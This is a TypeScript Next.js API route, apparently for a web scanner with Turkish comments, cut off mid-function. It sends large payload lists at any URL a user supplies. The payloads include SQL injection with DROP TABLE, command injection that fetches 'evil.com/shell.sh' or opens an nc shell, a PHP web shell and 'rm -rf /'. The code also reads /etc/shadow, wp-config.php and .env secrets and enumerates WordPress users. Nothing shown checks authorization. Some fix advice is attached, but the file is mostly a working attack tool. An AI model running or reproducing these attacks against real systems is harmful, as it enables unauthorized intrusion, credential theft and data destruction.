import { NextRequest, NextResponse } from 'next/server'
import { validateUrl, checkRateLimit } from '@/lib/security'

interface AttackResult {
  attackType: string
  target: string
  status: 'success' | 'failed' | 'blocked'
  severity: 'low' | 'medium' | 'high' | 'critical'
  payload: string
  response?: string
  dataExtracted?: string
  securityLayer?: string
  bypassed?: boolean
  vulnerability?: string // Hangi açıktan geçildi
  howToFix?: string // Nasıl kapatılır
  timestamp: string
}

interface PenetrationStats {
  totalAttacks: number
  successful: number
  failed: number
  blocked: number
  criticalFound: number
  dataExtracted: string[]
  securityLayers: {
    layer: string
    status: 'passed' | 'blocked'
    attacks: number
  }[]
}

interface PenetrationReport {
  url: string
  framework?: string
  frameworkVersion?: string
  attacks: AttackResult[]
  stats: PenetrationStats
  vulnerabilities: string[]
  recommendations: string[]
}

// Saldırı payload'ları
const ATTACK_PAYLOADS = {
  xss: [
    '<script>alert("XSS")</script>',
    '<img src=x onerror=alert("XSS")>',
    '<svg onload=alert("XSS")>',
    'javascript:alert("XSS")',
    '<iframe src="javascript:alert(\'XSS\')"></iframe>',
  ],
  sqlInjection: [
    // Basic SQL Injection
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 'a'='a",
    "admin'--",
    "' OR '1'='1'--",
    "' OR '1'='1'/*",
    "' OR '1'='1'#",
    // Union-based SQL Injection
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT user(),database(),version()--",
    "' UNION SELECT username,password FROM users--",
    // Error-based SQL Injection
    "' AND 1=CONVERT(int, @@version)--",
    "' AND 1=CAST(@@version AS int)--",
    "'; EXEC xp_cmdshell('whoami')--",
    "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    // Time-based SQL Injection
    "'; WAITFOR DELAY '00:00:05'--",
    "' OR SLEEP(5)--",
    "' AND IF(1=1,SLEEP(5),0)--",
    "' UNION SELECT IF(1=1,SLEEP(5),0)--",
    // Boolean-based SQL Injection
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND 'a'='a",
    "' AND 'a'='b",
    // MySQL specific
    "' OR 1=1#",
    "' OR 1=1/*",
    "' UNION SELECT NULL FROM information_schema.tables--",
    // PostgreSQL specific
    "' OR 1=1;--",
    "' UNION SELECT NULL FROM pg_database--",
    // MSSQL specific
    "'; EXEC sp_executesql N'SELECT 1'--",
    "' AND 1=1; EXEC xp_cmdshell('dir')--",
    // NoSQL Injection
    "' || 1==1",
    "' || 1==1//",
    "' || '1'=='1",
    "'; return true; var a='",
    // Advanced SQL Injection
    "'; DROP TABLE users--",
    "'; DROP DATABASE test--",
    "' UNION SELECT password FROM users WHERE username='admin'--",
    "' UNION SELECT @@version,user(),database()--",
    "' UNION SELECT table_name FROM information_schema.tables--",
    "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
  ],
  pathTraversal: [
    '../../../etc/passwd',
    '..\\..\\..\\windows\\system32\\config\\sam',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  ],
  commandInjection: [
    // Linux/Unix Command Injection
    '; ls -la',
    '| cat /etc/passwd',
    '&& whoami',
    '`id`',
    '$(whoami)',
    '; cat /etc/passwd',
    '| whoami',
    '&& id',
    '; id',
    '| id',
    '`whoami`',
    '$(id)',
    '; uname -a',
    '| uname -a',
    '&& uname -a',
    '; pwd',
    '| pwd',
    '&& pwd',
    '; ps aux',
    '| ps aux',
    '&& ps aux',
    '; netstat -an',
    '| netstat -an',
    '&& netstat -an',
    '; ifconfig',
    '| ifconfig',
    '&& ifconfig',
    '; cat /etc/shadow',
    '| cat /etc/shadow',
    '&& cat /etc/shadow',
    '; cat /proc/version',
    '| cat /proc/version',
    '&& cat /proc/version',
    '; cat /etc/hosts',
    '| cat /etc/hosts',
    '&& cat /etc/hosts',
    '; env',
    '| env',
    '&& env',
    '; wget http://evil.com/shell.sh',
    '| wget http://evil.com/shell.sh',
    '&& wget http://evil.com/shell.sh',
    '; curl http://evil.com/shell.sh',
    '| curl http://evil.com/shell.sh',
    '&& curl http://evil.com/shell.sh',
    '; nc -l -p 4444 -e /bin/sh',
    '| nc -l -p 4444 -e /bin/sh',
    '&& nc -l -p 4444 -e /bin/sh',
    // Windows Command Injection
    '& whoami',
    '| whoami',
    '&& whoami',
    '; whoami',
    '& dir',
    '| dir',
    '&& dir',
    '; dir',
    '& type C:\\Windows\\System32\\drivers\\etc\\hosts',
    '| type C:\\Windows\\System32\\drivers\\etc\\hosts',
    '&& type C:\\Windows\\System32\\drivers\\etc\\hosts',
    '; type C:\\Windows\\System32\\drivers\\etc\\hosts',
    '& ipconfig',
    '| ipconfig',
    '&& ipconfig',
    '; ipconfig',
    '& netstat -an',
    '| netstat -an',
    '&& netstat -an',
    '; netstat -an',
    '& systeminfo',
    '| systeminfo',
    '&& systeminfo',
    '; systeminfo',
    '& tasklist',
    '| tasklist',
    '&& tasklist',
    '; tasklist',
    '& powershell -Command "Get-Process"',
    '| powershell -Command "Get-Process"',
    '&& powershell -Command "Get-Process"',
    '; powershell -Command "Get-Process"',
    // Advanced Command Injection
    '; python -c "import os; os.system(\'whoami\')"',
    '| python -c "import os; os.system(\'whoami\')"',
    '&& python -c "import os; os.system(\'whoami\')"',
    '; perl -e "system(\'whoami\')"',
    '| perl -e "system(\'whoami\')"',
    '&& perl -e "system(\'whoami\')"',
    '; ruby -e "system(\'whoami\')"',
    '| ruby -e "system(\'whoami\')"',
    '&& ruby -e "system(\'whoami\')"',
    '; php -r "system(\'whoami\');"',
    '| php -r "system(\'whoami\');"',
    '&& php -r "system(\'whoami\');"',
    // Command Chaining
    '; ls -la; whoami; id',
    '| ls -la | whoami | id',
    '&& ls -la && whoami && id',
    '; cat /etc/passwd | grep root',
    '| cat /etc/passwd | grep root',
    '&& cat /etc/passwd && grep root',
  ],
  csrf: [
    '<form action="http://target.com/delete" method="POST"><input type="submit" value="Delete"></form>',
  ],
  fileUpload: [
    '<?php system($_GET["cmd"]); ?>',
    '<%eval request("cmd")%>',
    '#!/bin/bash\nrm -rf /',
  ],
  ssrf: [
    'http://localhost:22',
    'http://127.0.0.1:3306',
    'file:///etc/passwd',
    'gopher://127.0.0.1:6379',
  ],
  lfi: [
    '../../../../etc/passwd',
    '....//....//....//etc/passwd',
    '/etc/passwd%00',
    'php://filter/read=string.rot13/resource=index.php',
  ],
}

async function performAttack(
  url: string,
  attackType: string,
  payload: string,
  target: string
): Promise<AttackResult> {
  const timestamp = new Date().toLocaleString('tr-TR')
  
  try {
    // URL'yi normalize et
    let normalizedUrl = url.trim()
    if (!normalizedUrl.startsWith('http://') && !normalizedUrl.startsWith('https://')) {
      normalizedUrl = 'https://' + normalizedUrl
    }

    const urlObj = new URL(normalizedUrl)
    let attackUrl = normalizedUrl
    let securityLayer: string | undefined
    let bypassed = false
    let dataExtracted: string | undefined

    // Saldırı türüne göre URL oluştur
    if (attackType.includes('XSS') || attackType.includes('SQL')) {
      attackUrl = `${normalizedUrl}?q=${encodeURIComponent(payload)}`
    } else if (attackType.includes('Path Traversal') || attackType.includes('LFI')) {
      attackUrl = `${normalizedUrl}/${payload}`
    } else if (attackType.includes('Command Injection')) {
      attackUrl = `${normalizedUrl}?cmd=${encodeURIComponent(payload)}`
    }

    // HTTP isteği gönder
    const response = await fetch(attackUrl, {
      method: 'GET',
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'X-Forwarded-For': '127.0.0.1',
      },
      redirect: 'follow',
    })

    const responseText = await response.text()
    const responseHeaders: Record<string, string> = {}
    response.headers.forEach((value, key) => {
      responseHeaders[key.toLowerCase()] = value
    })

    // Güvenlik katmanlarını kontrol et
    const detectedSecurityLayers: string[] = []
    
    // WAF (Web Application Firewall) tespiti
    if (responseHeaders['x-waf-status'] || responseHeaders['x-protected-by'] || 
        responseHeaders['cf-ray'] || responseHeaders['server']?.includes('cloudflare') ||
        responseHeaders['server']?.includes('incapsula') || responseHeaders['server']?.includes('akamai') ||
        responseText.includes('blocked') || responseText.includes('forbidden') ||
        responseText.includes('security') || responseText.includes('firewall') ||
        response.status === 403 || response.status === 406) {
      detectedSecurityLayers.push('WAF (Web Application Firewall)')
    }
    
    // Rate Limiting tespiti
    if (responseHeaders['x-ratelimit-limit'] || responseHeaders['x-ratelimit-remaining'] ||
        responseHeaders['retry-after'] || response.status === 429 ||
        responseText.includes('rate limit') || responseText.includes('too many requests')) {
      detectedSecurityLayers.push('Rate Limiting')
    }
    
    // XSS Protection
    if (responseHeaders['x-xss-protection'] || responseHeaders['content-security-policy']) {
      detectedSecurityLayers.push('XSS Protection Header')
      if (responseText.includes(payload) || responseText.includes('alert')) {
        bypassed = true
      }
    } else if (attackType.includes('XSS')) {
      detectedSecurityLayers.push('XSS Protection Header (Missing)')
      bypassed = true
    }
    
    // SQL Injection Protection
    if (responseHeaders['x-sql-injection-protection'] || 
        responseText.includes('sql injection') || responseText.includes('invalid query') ||
        responseText.includes('database error') && !responseText.match(/mysql|postgres|mssql/i)) {
      detectedSecurityLayers.push('SQL Injection Protection')
    }
    
    // Input Validation
    if (responseText.includes('invalid input') || responseText.includes('validation error') ||
        responseText.includes('malformed') || responseText.includes('sanitized')) {
      detectedSecurityLayers.push('Input Validation')
    }
    
    // Frame Options
    if (responseHeaders['x-frame-options']) {
      detectedSecurityLayers.push('Frame Options (X-Frame-Options)')
    }
    
    // HSTS
    if (responseHeaders['strict-transport-security']) {
      detectedSecurityLayers.push('HSTS (HTTP Strict Transport Security)')
    }
    
    // Content Security Policy
    if (responseHeaders['content-security-policy']) {
      detectedSecurityLayers.push('Content Security Policy (CSP)')
    }
    
    // Referrer Policy
    if (responseHeaders['referrer-policy']) {
      detectedSecurityLayers.push('Referrer Policy')
    }
    
    // Permissions Policy
    if (responseHeaders['permissions-policy']) {
      detectedSecurityLayers.push('Permissions Policy')
    }
    
    // ModSecurity tespiti
    if (responseHeaders['server']?.includes('mod_security') || 
        responseText.includes('mod_security') || responseText.includes('modsecurity')) {
      detectedSecurityLayers.push('ModSecurity')
    }
    
    // Cloudflare tespiti
    if (responseHeaders['cf-ray'] || responseHeaders['server']?.includes('cloudflare') ||
        responseHeaders['cf-cache-status']) {
      detectedSecurityLayers.push('Cloudflare Protection')
    }
    
    // AWS WAF tespiti
    if (responseHeaders['x-amzn-requestid'] || responseHeaders['x-amzn-trace-id']) {
      detectedSecurityLayers.push('AWS WAF')
    }
    
    // Akamai tespiti
    if (responseHeaders['server']?.includes('akamai') || responseHeaders['x-akamai-transformed']) {
      detectedSecurityLayers.push('Akamai Protection')
    }
    
    // Sucuri tespiti
    if (responseHeaders['x-sucuri-id'] || responseHeaders['x-sucuri-cache']) {
      detectedSecurityLayers.push('Sucuri Firewall')
    }
    
    // Wordfence tespiti
    if (responseText.includes('wordfence') || responseText.includes('Wordfence')) {
      detectedSecurityLayers.push('Wordfence Security')
    }
    
    // İlk tespit edilen güvenlik katmanını securityLayer olarak ayarla
    securityLayer = detectedSecurityLayers.length > 0 ? detectedSecurityLayers.join(', ') : undefined
    
    // Eğer hiçbir koruma yoksa ve saldırı başarılıysa bypassed = true
    if (!securityLayer && attackType.includes('XSS')) {
      bypassed = true
    }

    // Saldırı başarılı mı kontrol et
    let status: 'success' | 'failed' | 'blocked' = 'failed'
    
    if (attackType.includes('XSS')) {
      if (responseText.includes(payload) || responseText.includes('alert')) {
        status = bypassed ? 'success' : 'blocked'
        if (status === 'success') {
          dataExtracted = `XSS payload başarıyla çalıştırıldı:\n\nPayload: ${payload}\n\nResponse içinde payload bulundu ve çalıştırıldı.`
        }
      }
    } else if (attackType.includes('SQL')) {
      // SQL injection için daha detaylı veri çıkarma
      const sqlErrorPatterns = [
        /mysql_fetch_array\(\)|mysql_fetch_assoc\(\)|mysql_fetch_row\(\)/i,
        /Warning:.*mysql_/i,
        /PostgreSQL.*ERROR/i,
        /Warning:.*pg_/i,
        /Microsoft.*ODBC.*SQL Server/i,
        /SQLServer JDBC Driver/i,
        /SQLException/i,
        /SQLiteException/i,
        /SQL syntax.*MySQL/i,
        /Warning:.*mysqli_/i,
        /PostgreSQL query failed/i,
        /Warning:.*pg_query\(\)/i,
        /Warning:.*oci_execute\(\)/i,
        /Microsoft OLE DB Provider for ODBC Drivers/i,
        /Microsoft JET Database Engine/i,
        /Access Database Engine/i,
        /SQL command not properly ended/i,
        /quoted string not properly terminated/i,
        /ORA-\d{5}/i,
        /Microsoft OLE DB Provider for SQL Server/i,
        /ODBC SQL Server Driver/i,
        /SQLServer JDBC Driver/i,
        /Incorrect syntax near/i,
        /Unclosed quotation mark/i,
        /You have an error in your SQL syntax/i,
        /Warning:.*mssql_/i,
        /Warning:.*odbc_/i,
        /Warning:.*oci_/i,
        /SQLSTATE\[\d{5}\]/i,
        /Fatal error.*call to.*mysql/i,
        /Call to undefined function.*mysql/i,
        /SQL.*syntax.*error/i,
        /database.*error/i,
        /SQL.*error/i,
        /syntax error.*near/i,
        /unexpected token/i,
        /invalid query/i,
      ]
      
      // SQL hata mesajı kontrolü
      let sqlErrorFound = false
      let sqlErrorDetails = ''
      
      for (const pattern of sqlErrorPatterns) {
        const match = responseText.match(pattern)
        if (match) {
          sqlErrorFound = true
          sqlErrorDetails = match[0]
          break
        }
      }
      
      // Veritabanı bilgileri çıkarma
      const dbVersion = responseText.match(/(MySQL|PostgreSQL|SQL Server|Oracle|SQLite)[\s\/]?(\d+\.\d+\.\d+|\d+\.\d+)/i)
      const dbUser = responseText.match(/user[:\s=]+([a-zA-Z0-9_@.-]+)/i)
      const dbName = responseText.match(/database[:\s=]+([a-zA-Z0-9_]+)/i)
      const dbHost = responseText.match(/host[:\s=]+([a-zA-Z0-9.-]+)/i)
      
      // SQL injection başarılı mı kontrol et
      if (sqlErrorFound) {
        status = 'success'
        let extractedInfo = `🔴 SQL Injection Hatası Tespit Edildi!\n\n`
        extractedInfo += `Hata Detayı: ${sqlErrorDetails}\n\n`
        if (dbVersion) extractedInfo += `Veritabanı Versiyonu: ${dbVersion[0]}\n`
        if (dbUser) extractedInfo += `Veritabanı Kullanıcısı: ${dbUser[1]}\n`
        if (dbName) extractedInfo += `Veritabanı Adı: ${dbName[1]}\n`
        if (dbHost) extractedInfo += `Veritabanı Host: ${dbHost[1]}\n`
        extractedInfo += `\nVeritabanı yapısı ve bilgileri ifşa olabilir.\n\n`
        extractedInfo += `Tam Hata Mesajı:\n${responseText.match(/(error|mysql|sql|syntax|database)[^<]{0,500}/i)?.[0] || responseText.substring(0, 1000)}`
        dataExtracted = extractedInfo
      } else if (responseText.length > 100 && responseText.match(/select|insert|update|delete|from|where|union|order by|group by/i)) {
        // SQL injection başarılı olabilir, response'u kontrol et
        const sqlKeywords = responseText.match(/(SELECT|INSERT|UPDATE|DELETE|FROM|WHERE|UNION|ORDER BY|GROUP BY)[^<]{0,200}/gi)
        if (sqlKeywords && sqlKeywords.length > 0) {
          status = 'success'
          let extractedInfo = `✅ SQL Injection Başarılı - Veri Çıkarıldı!\n\n`
          extractedInfo += `Tespit Edilen SQL Komutları:\n${sqlKeywords.slice(0, 10).join('\n')}\n\n`
          if (dbVersion) extractedInfo += `Veritabanı Versiyonu: ${dbVersion[0]}\n`
          if (dbUser) extractedInfo += `Veritabanı Kullanıcısı: ${dbUser[1]}\n`
          if (dbName) extractedInfo += `Veritabanı Adı: ${dbName[1]}\n`
          extractedInfo += `\nÇıkarılan Veri:\n${responseText.substring(0, 2000)}${responseText.length > 2000 ? '\n\n... (devamı kesildi)' : ''}`
          dataExtracted = extractedInfo
        }
      } else if (responseText.match(/true|false|1=1|1=2/i) && payload.includes('OR') || payload.includes('AND')) {
        // Boolean-based SQL injection kontrolü
        status = 'success'
        dataExtracted = `✅ Boolean-based SQL Injection tespit edildi!\n\nPayload: ${payload}\n\nResponse farklılıkları ile veritabanı bilgileri çıkarılabilir.`
      }
    } else if (attackType.includes('Path Traversal') || attackType.includes('LFI')) {
      if (responseText.includes('root:') || responseText.includes('bin/bash') || responseText.includes('<?php')) {
        status = 'success'
        // Tam dosya içeriğini göster (maksimum 5000 karakter)
        dataExtracted = responseText.length > 5000 
          ? responseText.substring(0, 5000) + '\n\n... (devamı kesildi, toplam ' + responseText.length + ' karakter)'
          : responseText
      }
    } else if (attackType.includes('Command Injection')) {
      // Command injection için daha detaylı tespit
      const commandPatterns = [
        /uid=\d+\([^)]+\)\s+gid=\d+/i, // Linux id command
        /groups=\d+/i,
        /whoami/i,
        /pwd/i,
        /ls\s+-/i,
        /cat\s+\//i,
        /uname\s+-a/i,
        /ps\s+aux/i,
        /netstat\s+-an/i,
        /ifconfig/i,
        /ipconfig/i,
        /systeminfo/i,
        /tasklist/i,
        /dir\s+C:\\/i,
        /type\s+C:\\/i,
        /Volume\s+Serial/i, // Windows dir output
        /Windows\s+IP\s+Configuration/i, // Windows ipconfig output
        /Microsoft\s+Windows/i, // Windows systeminfo output
        /Image\s+Name/i, // Windows tasklist output
        /root:.*:0:0:/i, // /etc/passwd content
        /bin\/bash/i,
        /bin\/sh/i,
        /\/usr\/bin\/python/i,
        /\/usr\/bin\/perl/i,
        /\/usr\/bin\/ruby/i,
        /\/usr\/bin\/php/i,
        /Linux\s+version/i,
        /kernel\s+version/i,
        /total\s+\d+/i, // ls -la output
        /drwx/i, // directory permissions
        /-rwx/i, // file permissions
        /Permission\s+denied/i,
        /command\s+not\s+found/i,
        /sh:\s+/i,
        /bash:\s+/i,
        /cmd\.exe/i,
        /powershell/i,
      ]
      
      let commandFound = false
      let commandOutput = ''
      
      for (const pattern of commandPatterns) {
        const match = responseText.match(pattern)
        if (match) {
          commandFound = true
          commandOutput += match[0] + '\n'
        }
      }
      
      // Komut çıktısı bulundu mu kontrol et
      if (commandFound || responseText.match(/uid=|gid=|groups=|whoami|pwd|ls|cat|uname|ps|netstat|ifconfig|ipconfig|systeminfo|tasklist|dir|type/i)) {
        status = 'success'
        let extractedInfo = `🔴 Command Injection Başarılı!\n\n`
        extractedInfo += `Payload: ${payload}\n\n`
        
        // Sistem bilgileri çıkarma
        const whoamiMatch = responseText.match(/whoami[^\n]*\n([^\n]+)/i)
        const idMatch = responseText.match(/uid=(\d+)\(([^)]+)\)/i)
        const pwdMatch = responseText.match(/pwd[^\n]*\n([^\n]+)/i)
        const unameMatch = responseText.match(/uname[^\n]*\n([^\n]+)/i)
        
        if (whoamiMatch) extractedInfo += `Kullanıcı: ${whoamiMatch[1]}\n`
        if (idMatch) extractedInfo += `UID: ${idMatch[1]}, Kullanıcı: ${idMatch[2]}\n`
        if (pwdMatch) extractedInfo += `Çalışma Dizini: ${pwdMatch[1]}\n`
        if (unameMatch) extractedInfo += `Sistem Bilgisi: ${unameMatch[1]}\n`
        
        extractedInfo += `\nKomut Çıktısı:\n${commandOutput || responseText.substring(0, 2000)}${responseText.length > 2000 ? '\n\n... (devamı kesildi)' : ''}`
        dataExtracted = extractedInfo
      }
    }

    // Eğer güvenlik katmanı varsa ve bypass edilmediyse blocked
    if (securityLayer && !bypassed && status === 'success') {
      status = 'blocked'
    }

    // Tam response'u gönder (maksimum 10000 karakter)
    const fullResponse = responseText.length > 10000 
      ? responseText.substring(0, 10000) + '\n\n... (devamı kesildi, toplam ' + responseText.length + ' karakter)'
      : responseText

    let vulnerability: string | undefined
    let howToFix: string | undefined
    
    if (status === 'success') {
      if (attackType.includes('XSS')) {
        vulnerability = 'XSS (Cross-Site Scripting) açığı - Kullanıcı girdileri filtrelenmiyor'
        howToFix = 'Input validation ve output encoding yapın. Content-Security-Policy header\'ı ekleyin. HTML encode kullanın: htmlspecialchars() veya DOMPurify kütüphanesi.'
      } else if (attackType.includes('SQL')) {
        vulnerability = 'SQL Injection açığı - Veritabanı sorguları güvensiz'
        howToFix = 'Prepared statements kullanın. Örnek PHP: $stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?"); $stmt->execute([$id]); Input sanitization yapın.'
      } else if (attackType.includes('Path Traversal') || attackType.includes('LFI')) {
        vulnerability = 'Path Traversal / Local File Inclusion açığı - Dosya yolu kontrolü yok'
        howToFix = 'File path validation yapın. Whitelist kullanın. Kullanıcı girdilerini direkt dosya yolu olarak kullanmayın. Basename() fonksiyonu kullanın.'
      } else if (attackType.includes('Command Injection')) {
        vulnerability = 'Command Injection açığı - Sistem komutları güvensiz çalıştırılıyor'
        howToFix = 'System command execution\'ı kaldırın veya kısıtlayın. Eğer gerekliyse, sadece whitelist\'teki komutlara izin verin. Shell escape kullanın: escapeshellarg()'
      }
    }
    
    return {
      attackType,
      target,
      status,
      severity: status === 'success' ? (attackType.includes('SQL') || attackType.includes('Command') ? 'critical' : 'high') : 'low',
      payload,
      response: fullResponse,
      dataExtracted,
      securityLayer,
      bypassed,
      vulnerability,
      howToFix,
      timestamp,
    }
  } catch (error) {
    return {
      attackType,
      target,
      status: 'failed',
      severity: 'low',
      payload,
      timestamp,
    }
  }
}

async function detectFramework(url: string): Promise<{framework: string, version?: string, technologies: string[]}> {
  try {
    const response = await fetch(url, {
      headers: {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
      },
    })
    const html = await response.text()
    const headers: Record<string, string> = {}
    response.headers.forEach((value, key) => {
      headers[key.toLowerCase()] = value
    })

    const technologies: string[] = []
    let framework = 'Unknown'
    let version: string | undefined

    // React tespiti
    if (html.includes('__REACT_DEVTOOLS__') || html.includes('react') || html.includes('React')) {
      framework = 'React'
      technologies.push('React')
      const reactVersion = html.match(/react[\/-]?(\d+\.\d+\.\d+)/i)?.[1]
      if (reactVersion) version = reactVersion
    }

    // Next.js tespiti
    if (html.includes('__NEXT_DATA__') || html.includes('_next/static')) {
      framework = 'Next.js'
      technologies.push('Next.js', 'React')
      const nextData = html.match(/__NEXT_DATA__[^>]*>([^<]+)/)?.[1]
      if (nextData) {
        try {
          const data = JSON.parse(nextData)
          version = data.buildId || data.version
        } catch {}
      }
    }

    // Angular tespiti
    if (html.includes('ng-') || html.includes('angular') || html.includes('Angular')) {
      framework = 'Angular'
      technologies.push('Angular')
      const angularVersion = html.match(/angular[\/-]?(\d+\.\d+\.\d+)/i)?.[1]
      if (angularVersion) version = angularVersion
    }

    // Vue.js tespiti
    if (html.includes('vue') || html.includes('Vue') || html.includes('__VUE__')) {
      framework = 'Vue.js'
      technologies.push('Vue.js')
    }

    // WordPress tespiti
    if (html.includes('wp-content') || html.includes('wp-includes') || html.includes('wordpress')) {
      framework = 'WordPress'
      technologies.push('WordPress', 'PHP')
      const wpVersion = html.match(/wp[\/-]?(\d+\.\d+\.\d+)/i)?.[1] || headers['x-powered-by']?.match(/PHP\/(\d+\.\d+)/)?.[1]
      if (wpVersion) version = wpVersion
    }

    // Laravel tespiti
    if (html.includes('laravel') || headers['x-powered-by']?.includes('Laravel')) {
      framework = 'Laravel'
      technologies.push('Laravel', 'PHP')
    }

    return { framework, version, technologies }
  } catch {
    return { framework: 'Unknown', technologies: [] }
  }
}

async function performFrameworkSpecificAttacks(
  url: string,
  framework: string,
  technologies: string[]
): Promise<AttackResult[]> {
  const attacks: AttackResult[] = []
  
  // Framework'e özel saldırılar
  if (framework === 'WordPress') {
    // WordPress'e özel saldırılar
    const wpAttacks = [
      { path: '/wp-admin/', type: 'WordPress Admin Panel Discovery' },
      { path: '/wp-login.php', type: 'WordPress Login Page Discovery' },
      { path: '/wp-config.php', type: 'WordPress Config File Access' },
      { path: '/wp-content/uploads/', type: 'WordPress Upload Directory Access' },
      { path: '/xmlrpc.php', type: 'WordPress XML-RPC Attack' },
      { path: '/wp-json/wp/v2/users', type: 'WordPress REST API User Enumeration' },
    ]
    
    for (const attack of wpAttacks) {
      try {
        const attackUrl = `${url}${attack.path}`
        const response = await fetch(attackUrl, {
          headers: {
            'User-Agent': 'Mozilla/5.0',
          },
        })
        const responseText = await response.text()
        
        let dataExtracted: string | undefined
        let status: 'success' | 'failed' | 'blocked' = 'failed'
        
        if (attack.path.includes('wp-config.php') && (responseText.includes('DB_PASSWORD') || responseText.includes('DB_USER'))) {
          status = 'success'
          const dbPassword = responseText.match(/DB_PASSWORD\s*,\s*["']([^"']+)["']/)?.[1]
          const dbUser = responseText.match(/DB_USER\s*,\s*["']([^"']+)["']/)?.[1]
          const dbName = responseText.match(/DB_NAME\s*,\s*["']([^"']+)["']/)?.[1]
          dataExtracted = `🔴 KRİTİK: WordPress config dosyası erişilebilir!\n\nVeritabanı Bilgileri:\n- Kullanıcı: ${dbUser || 'Bulunamadı'}\n- Şifre: ${dbPassword ? dbPassword.substring(0, 10) + '***' : 'Bulunamadı'}\n- Veritabanı: ${dbName || 'Bulunamadı'}\n\nTam içerik:\n${responseText.substring(0, 3000)}`
        } else if (attack.path.includes('users') && (responseText.includes('"id"') || responseText.includes('"name"'))) {
          status = 'success'
          const users = responseText.match(/"name"\s*:\s*"([^"]+)"/g) || []
          const emails = responseText.match(/"email"\s*:\s*"([^"]+)"/g) || []
          const userIds = responseText.match(/"id"\s*:\s*(\d+)/g) || []
          dataExtracted = `✅ WordPress REST API User Enumeration başarılı!\n\nÇıkarılan Bilgiler:\n- Kullanıcı ID'leri: ${userIds.join(', ')}\n- Kullanıcı Adları: ${users.join(', ')}\n- Email Adresleri: ${emails.join(', ')}\n\nBu bilgiler brute force saldırıları için kullanılabilir!`
        } else if (response.status === 200 && responseText.length > 100) {
          status = 'success'
          dataExtracted = `✅ Erişim başarılı: ${attack.path}\n\nBu endpoint erişilebilir ve bilgiler ifşa edilebilir.\n\nResponse:\n${responseText.substring(0, 2000)}`
        }
        
        let vulnerability: string | undefined
        let howToFix: string | undefined
        
        if (status === 'success') {
          if (attack.path.includes('wp-config.php')) {
            vulnerability = 'WordPress wp-config.php dosyası web root içinde erişilebilir durumda'
            howToFix = 'wp-config.php dosyasını web root dışına taşıyın (örnek: bir üst dizine). .htaccess ile erişimi engelleyin: <Files wp-config.php> order allow,deny deny from all </Files>'
          } else if (attack.path.includes('users')) {
            vulnerability = 'WordPress REST API user enumeration açığı - Kullanıcı bilgileri ifşa ediliyor'
            howToFix = 'functions.php dosyasına ekleyin: add_filter(\'rest_endpoints\', function($endpoints) { if (isset($endpoints[\'/wp/v2/users\'])) { unset($endpoints[\'/wp/v2/users\']); } return $endpoints; });'
          } else {
            vulnerability = `${attack.path} endpoint\'i korunmasız ve erişilebilir`
            howToFix = 'Bu endpoint\'e erişimi kısıtlayın veya authentication ekleyin'
          }
        }
        
        attacks.push({
          attackType: attack.type,
          target: attack.path,
          status,
          severity: status === 'success' ? 'high' : 'low',
          payload: attackUrl,
          response: responseText.substring(0, 5000),
          dataExtracted,
          securityLayer: 'WordPress Security',
          bypassed: status === 'success',
          vulnerability,
          howToFix,
          timestamp: new Date().toLocaleString('tr-TR'),
        })
        
        await new Promise(resolve => setTimeout(resolve, 300))
      } catch (error) {
        // Hata durumunda devam et
      }
    }
  }

  // React/Next.js'e özel saldırılar
  if (framework === 'React' || framework === 'Next.js') {
    const reactAttacks = [
      { path: '/api/', type: 'React API Endpoint Discovery' },
      { path: '/_next/static/', type: 'Next.js Static Files Access' },
      { path: '/.env', type: 'Environment File Access' },
      { path: '/.env.local', type: 'Local Environment File Access' },
    ]
    
    for (const attack of reactAttacks) {
      try {
        const attackUrl = `${url}${attack.path}`
        const response = await fetch(attackUrl)
        const responseText = await response.text()
        
        let dataExtracted: string | undefined
        let status: 'success' | 'failed' | 'blocked' = 'failed'
        
        if (attack.path.includes('.env') && (responseText.includes('API_KEY') || responseText.includes('SECRET') || responseText.includes('PASSWORD'))) {
          status = 'success'
          const apiKeys = responseText.match(/(API_KEY|SECRET|PASSWORD|TOKEN)\s*=\s*([^\n]+)/g) || []
          dataExtracted = `🔴 KRİTİK: Environment dosyası erişilebilir!\n\nBulunan Hassas Bilgiler:\n${apiKeys.map(k => `- ${k}`).join('\n')}\n\nTam içerik:\n${responseText}`
        } else if (response.status === 200 && responseText.length > 50) {
          status = 'success'
          dataExtracted = `✅ Erişim başarılı: ${attack.path}\n\nBu endpoint erişilebilir ve bilgiler ifşa edilebilir.\n\nResponse:\n${responseText.substring(0, 2000)}`
        }
        
        let vulnerability: string | undefined
        let howToFix: string | undefined
        
        if (status === 'success') {
          if (attack.path.includes('.env')) {
            vulnerability = 'Environment dosyası (.env) public klasöründe erişilebilir - Tüm API key\'ler ve şifreler ifşa edilmiş'
            howToFix = '.env dosyasını public klasöründen kaldırın. Next.js\'de sadece server-side\'da kullanın. .gitignore\'a ekleyin. Production\'da environment variable\'ları server\'da ayarlayın, client-side\'a expose etmeyin.'
          } else {
            vulnerability = `${attack.path} endpoint\'i korunmasız ve erişilebilir`
            howToFix = 'Bu endpoint\'e authentication ve rate limiting ekleyin. API route\'larını koruyun.'
          }
        }
        
        attacks.push({
          attackType: attack.type,
          target: attack.path,
          status,
          severity: status === 'success' ? 'critical' : 'low',
          payload: attackUrl,
          response: responseText.substring(0, 5000),
          dataExtracted,
          securityLayer: 'React/Next.js Security',
          bypassed: status === 'success',
          vulnerability,
          howToFix,
          timestamp: new Date().toLocaleString('tr-TR'),
        })
        
        await new Promise(resolve => setTimeout(resolve, 300))
      } catch (error) {
        // Hata durumunda devam et
      }
    }
  }

  return attacks
}

async function extractSensitiveData(html: string, url: string): Promise<string[]> {
  const sensitiveData: string[] = []
  
  // Email adresleri (sadece gerçek saldırı sonucu olanlar)
  const emails = html.match(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g) || []
